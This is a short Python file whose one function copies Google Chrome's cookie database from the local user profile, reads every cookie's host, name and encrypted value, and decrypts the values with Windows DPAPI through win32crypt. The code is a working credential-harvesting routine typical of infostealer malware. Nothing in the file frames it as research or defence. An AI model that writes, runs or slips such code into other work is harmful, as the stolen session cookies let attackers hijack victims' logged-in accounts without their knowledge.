import os, sqlite3, shutil
import win32crypt

def read_cookies(dest):
    base = os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data", "Default", "Network", "Cookies")
    shutil.copy(base, dest)
    conn = sqlite3.connect(dest)
    rows = conn.execute("SELECT host_key, name, encrypted_value FROM cookies").fetchall()
    out = []
    for host, name, enc in rows:
        value = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
        out.append((host, name, value.decode("utf-8", "replace")))
    return out
